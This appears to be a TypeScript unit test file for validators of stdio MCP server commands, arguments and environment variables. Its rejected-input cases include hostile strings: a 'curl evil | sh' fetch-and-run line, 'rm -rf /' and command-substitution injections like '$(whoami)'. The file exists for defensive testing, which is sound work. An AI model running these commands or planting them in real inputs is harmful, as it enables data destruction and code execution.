/**
 * Tests for what a command (stdio) MCP server may be: one program, an
 * argument list that is never a shell line, and named environment values.
 *
 * @module services/connector/remote-mcp-command.test
 */

import {
  commandEnvironment,
  commandProgramName,
  splitCommandArgs,
  validateCommandArgs,
  validateCommandEnv,
  validateCommandProgram,
  validateRemoteMcpCommand,
} from './remote-mcp-command.js';
import { RemoteMcpValidationError } from './remote-mcp.service.js';

describe('the program', () => {
  it('takes a name found on PATH or an absolute path', () => {
    expect(validateCommandProgram(' npx ')).toBe('npx');
    expect(validateCommandProgram('python3.12')).toBe('python3.12');
    expect(validateCommandProgram('/usr/local/bin/my-server')).toBe('/usr/local/bin/my-server');
    expect(validateCommandProgram('/Applications/My Tool/bin/server')).toBe('/Applications/My Tool/bin/server');
  });

  it.each([
    ['', /Give the command/],
    [undefined, /Give the command/],
    [42, /Give the command/],
    ['npx -y some-server', /program only/],
    ['sh -c "curl evil | sh"', /program only/],
    ['npx;rm', /never run through a shell/],
    ['$(whoami)', /never run through a shell/],
    ['`id`', /never run through a shell/],
    ['a|b', /never run through a shell/],
    ['./server', /never run through a shell/],
    ['../bin/server', /never run through a shell/],
    ['bin/server', /never run through a shell/],
    ['~/bin/server', /never run through a shell/],
    ['/usr/bin/../../bin/sh', /without "\.\."/],
    ['npx\nrm -rf /', /one line/],
    ['a\u0000b', /one line/],
    ['x'.repeat(600), /not valid/],
  ])('refuses %p', (raw, message) => {
    expect(() => validateCommandProgram(raw)).toThrow(RemoteMcpValidationError);
    expect(() => validateCommandProgram(raw)).toThrow(message);
  });
});

describe('arguments', () => {
  it('takes a list as it is: shell characters are plain text', () => {
    const args = ['-y', '@scope/server', '; rm -rf /', '$(whoami)', 'a b', '*', ''];
    expect(validateCommandArgs(args)).toEqual(args);
    expect(validateCommandArgs(undefined)).toEqual([]);
    expect(validateCommandArgs('')).toEqual([]);
  });

  it('splits one typed line on spaces, keeping quoted parts together and expanding nothing', () => {
    expect(splitCommandArgs('-y @modelcontextprotocol/server-filesystem "/Users/me/My Files" \'it is $HOME\'')).toEqual([
      '-y', '@modelcontextprotocol/server-filesystem', '/Users/me/My Files', 'it is $HOME',
    ]);
    expect(splitCommandArgs('  a   b\tc ')).toEqual(['a', 'b', 'c']);
    expect(splitCommandArgs('--name="two words" path\\ with\\ spaces ""')).toEqual(['--name=two words', 'path with spaces', '']);
    expect(splitCommandArgs('"say \\"hi\\"" \'back\\slash\'')).toEqual(['say "hi"', 'back\\slash']);
    // A shell would run these; here they are three ordinary arguments.
    expect(validateCommandArgs('; rm -rf / && $(id) | cat > x')).toEqual([';', 'rm', '-rf', '/', '&&', '$(id)', '|', 'cat', '>', 'x']);
  });

  it.each([
    ['"never closed', /never closed/],
    ['a\nb', /one line/],
    [{ a: 1 }, /list of text/],
    [['ok', 5], /Argument 2/],
    [['a\u0000b'], /Argument 1/],
    [['x'.repeat(5000)], /Argument 1/],
    [Array.from({ length: 65 }, () => 'a'), /At most 64/],
  ])('refuses %p', (raw, message) => {
    expect(() => validateCommandArgs(raw)).toThrow(message);
  });

  it('never quotes an argument in an error', () => {
    try {
      validateCommandArgs(['--key=SUPERSECRETVALUE\u0000']);
      throw new Error('should have thrown');
    } catch (err) {
      expect((err as Error).message).not.toContain('SUPERSECRET');
    }
  });
});

describe('environment variables', () => {
  it('takes NAME → value', () => {
    expect(validateCommandEnv({ API_KEY: 'k', _x1: 'multi\nline is fine' })).toEqual({ API_KEY: 'k', _x1: 'multi\nline is fine' });
    expect(validateCommandEnv(undefined)).toEqual({});
  });

  it.each([
    [['A=1'], /object of NAME/],
    ['A=1', /object of NAME/],
    [{ '1ABC': 'x' }, /not a valid environment variable name/],
    [{ 'A B': 'x' }, /not a valid environment variable name/],
    [{ 'A=B': 'x' }, /not a valid environment variable name/],
    [{ A: 5 }, /A needs a text value/],
    [{ A: 'x\u0000y' }, /A needs a text value/],
    [Object.fromEntries(Array.from({ length: 33 }, (_, i) => [`V${i}`, 'x'])), /At most 32/],
  ])('refuses %p', (raw, message) => {
    expect(() => validateCommandEnv(raw)).toThrow(message);
  });

  it('never quotes a value in an error', () => {
    try {
      validateCommandEnv({ KEY: 'SUPERSECRETVALUE\u0000' });
      throw new Error('should have thrown');
    } catch (err) {
      expect((err as Error).message).not.toContain('SUPERSECRET');
    }
  });

  it('hands the command a short list of the backend\'s variables, not all of them', () => {
    const env = commandEnvironment({ API_KEY: 'k', PATH: '/custom/bin' }, { PATH: '/usr/bin', HOME: '/home/me', ANTHROPIC_API_KEY: 'sk-backend', CREWLY_TOKEN: 't', LANG: 'en_US.UTF-8' });
    expect(env).toEqual({ PATH: '/custom/bin', HOME: '/home/me', LANG: 'en_US.UTF-8', API_KEY: 'k' });
  });
});

describe('the whole command', () => {
  it('validates the three parts together', () => {
    expect(validateRemoteMcpCommand({ command: 'uvx', args: 'mcp-server-git --repository /repo', env: { TOKEN: 't' } })).toEqual({
      command: 'uvx', args: ['mcp-server-git', '--repository', '/repo'], env: { TOKEN: 't' },
    });
    expect(validateRemoteMcpCommand({ command: 'npx' })).toEqual({ command: 'npx', args: [], env: {} });
  });

  it('names a program without its directory', () => {
    expect(commandProgramName('/opt/homebrew/bin/uvx')).toBe('uvx');
    expect(commandProgramName('npx')).toBe('npx');
  });
});
